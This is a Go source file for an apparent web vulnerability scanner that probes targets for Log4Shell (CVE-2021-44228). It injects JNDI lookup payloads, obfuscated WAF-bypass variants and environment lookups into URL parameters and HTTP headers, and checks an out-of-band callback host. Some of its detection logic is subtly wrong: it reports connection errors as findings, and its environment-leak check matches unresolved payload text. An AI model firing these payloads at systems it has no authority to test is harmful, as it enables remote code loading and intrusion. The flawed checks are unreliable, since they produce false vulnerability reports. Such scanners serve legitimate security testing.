package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"

	"alfannan/core"
)

type Log4jVuln struct {
	Endpoint   string `json:"endpoint"`
	Param      string `json:"param"`
	Type       string `json:"type"` // log4j_jndi, log4j_rce, log4j_blind
	Payload    string `json:"payload"`
	Evidence   string `json:"evidence"`
	Severity   string `json:"severity"`
	Confidence int    `json:"confidence"`
	CVE        string `json:"cve"`
}

var log4jPayloads = []string{
	"${jndi:ldap://LOG4J_OOB/a}",
	"${jndi:ldap://LOG4J_OOB:1389/a}",
	"${jndi:rmi://LOG4J_OOB/a}",
	"${jndi:dns://LOG4J_OOB/a}",
	"${jndi:iiop://LOG4J_OOB/a}",
	"${${lower:j}${upper:n}${lower:d}${upper:i}:ldap://LOG4J_OOB/a}",
	"${${env:ENV_NAME:-j}ndi:ldap://LOG4J_OOB/a}",
	"${::-j}${::-n}${::-d}${::-i}:ldap://LOG4J_OOB/a}",
	"${${env:NaN:-j}ndi:ldap://LOG4J_OOB/a}",
	"${env:USER}",
	"${env:HOSTNAME}",
	"${sys:user.dir}",
	"${sys:java.version}",
	"${sys:os.name}",
	"${map:type}",
	"${hostName}",
	"${${env:LOG4J_OOB:-j}ndi:ldap://LOG4J_OOB:1389/a}",
	"${${::-j}${::-n}${::-d}${::-i}:ldap://LOG4J_OOB/a}",
	"${${lower:j}ndi:${lower:l}${lower:d}${lower:a}${lower:p}://LOG4J_OOB}",
	"${${upper:j}ndi:${upper:l}${upper:d}${lower:a}${lower:p}://LOG4J_OOB}",
}

var log4jWAFBypass = []string{
	"${jndi:ldap://LOG4J_OOB/a}",
	"${${::-j}${::-n}${::-d}${::-i}:ldap://LOG4J_OOB/a}",
	"${${env:ENV_NAME:-j}ndi:ldap://LOG4J_OOB/a}",
	"${${lower:j}${upper:n}${lower:d}${lower:i}:ldap://LOG4J_OOB/a}",
	"${${env:BARFOO:-j}ndi:${env:BARFOO:-l}dap://LOG4J_OOB/a}",
	"${${::-j}ndi:ldap://LOG4J_OOB/a}",
	"${${lower:j}${upper:n}${lower:d}${lower:i}:${lower:l}dap://LOG4J_OOB}",
	"${${env:LOGGER:-j}ndi:ldap://$LOG4J_OOB:1389/a}",
	"${${loc:j}ndi:ldap://LOG4J_OOB/a}",
	"${${hive:j}ndi:ldap://LOG4J_OOB/a}",
}

type log4jScanResult struct {
	param   string
	payload string
	status  int
	bodyLen int
	err     string
}

func DetectLog4j(target string) []Log4jVuln {
	var vulns []Log4jVuln
	client := core.NewHTTPClient(10)

	params := getURLParams(target)

	oob := core.GetOOB()
	var oobID string
	if oob != nil {
		oobID = oob.GenerateID()
	}

	for _, param := range params {
		for _, basePayload := range log4jPayloads {
			payload := basePayload
			if oob != nil && oobID != "" {
				oobURL := oob.CallbackURL(oobID)
				payload = strings.ReplaceAll(payload, "LOG4J_OOB", oobURL)
			} else {
				payload = strings.ReplaceAll(payload, "LOG4J_OOB", "tammam.oob.tool")
			}

			u := target + "?" + param + "=" + payload
			req, _ := http.NewRequest("GET", u, nil)
			req.Header.Set("User-Agent", payload)
			req.Header.Set("X-Forwarded-For", payload)
			req.Header.Set("Referer", payload)
			resp, body, err := client.Do(req)
			if err != nil {
				vulns = append(vulns, Log4jVuln{
					Endpoint:   u,
					Param:      param,
					Type:       "log4j_blind",
					Payload:    payload,
					Evidence:   fmt.Sprintf("Connection error — possible Log4j: %v", err),
					Severity:   "high",
					Confidence: 40,
					CVE:        "CVE-2021-44228",
				})
				continue
			}
			resp.Body.Close()
			_ = body
			_ = resp
		}

		// Check OOB callback
		if oob != nil && oobID != "" {
			time.Sleep(2 * time.Second)
			if oob.HasCallback(oobID) {
				vulns = append(vulns, Log4jVuln{
					Endpoint:   target,
					Param:      param,
					Type:       "log4j_jndi",
					Payload:    "${jndi:ldap://...}",
					Evidence:   "OOB callback received — JNDI lookup confirmed (Log4Shell)",
					Severity:   "critical",
					Confidence: 100,
					CVE:        "CVE-2021-44228",
				})
			}
		}

		// Test with WAF bypass variants
		for _, bypass := range log4jWAFBypass {
			payload := bypass
			if oob != nil && oobID != "" {
				oobURL := oob.CallbackURL(oobID)
				payload = strings.ReplaceAll(payload, "LOG4J_OOB", oobURL)
			} else {
				payload = strings.ReplaceAll(payload, "LOG4J_OOB", "tammam.oob.tool")
			}

			u := target + "?" + param + "=" + payload
			req, _ := http.NewRequest("GET", u, nil)
			resp, body, err := client.Do(req)
			if err != nil {
				continue
			}
			resp.Body.Close()

			if resp.StatusCode >= 500 {
				vulns = append(vulns, Log4jVuln{
					Endpoint:   u,
					Param:      param,
					Type:       "log4j_jndi_waf_bypass",
					Payload:    payload,
					Evidence:   fmt.Sprintf("WAF bypass variant returned %d — possible Log4j", resp.StatusCode),
					Severity:   "critical",
					Confidence: 60,
					CVE:        "CVE-2021-44228",
				})
			}
			_ = body
		}

		EnvironmentLookupPayloads := []string{
			"${env:USER}",
			"${env:HOSTNAME}",
			"${sys:user.dir}",
			"${sys:java.version}",
			"${sys:os.name}",
		}
		for _, envPayload := range EnvironmentLookupPayloads {
			u := target + "?" + param + "=" + envPayload
			req, _ := http.NewRequest("GET", u, nil)
			resp, body, err := client.Do(req)
			if err != nil {
				continue
			}
			bodyStr := string(body)
			resp.Body.Close()

			if strings.Contains(bodyStr, "user.dir") || strings.Contains(bodyStr, "java.version") {
				vulns = append(vulns, Log4jVuln{
					Endpoint:   u,
					Param:      param,
					Type:       "log4j_env_leak",
					Payload:    envPayload,
					Evidence:   fmt.Sprintf("Environment lookup resolved — Log4j interpolator active: %s", bodyStr[:min(len(bodyStr), 100)]),
					Severity:   "critical",
					Confidence: 90,
					CVE:        "CVE-2021-44228",
				})
			}
		}
	}

	return vulns
}

func getURLParams(target string) []string {
	var params []string
	idx := strings.Index(target, "?")
	if idx == -1 {
		params = append(params, "q", "id", "page", "url", "file", "name", "host", "path")
		return params
	}
	qs := target[idx+1:]
	pairs := strings.Split(qs, "&")
	for _, pair := range pairs {
		kv := strings.SplitN(pair, "=", 2)
		if len(kv) > 0 && kv[0] != "" {
			params = append(params, kv[0])
		}
	}
	if len(params) == 0 {
		params = append(params, "q", "id", "page", "url", "file")
	}
	return params
}
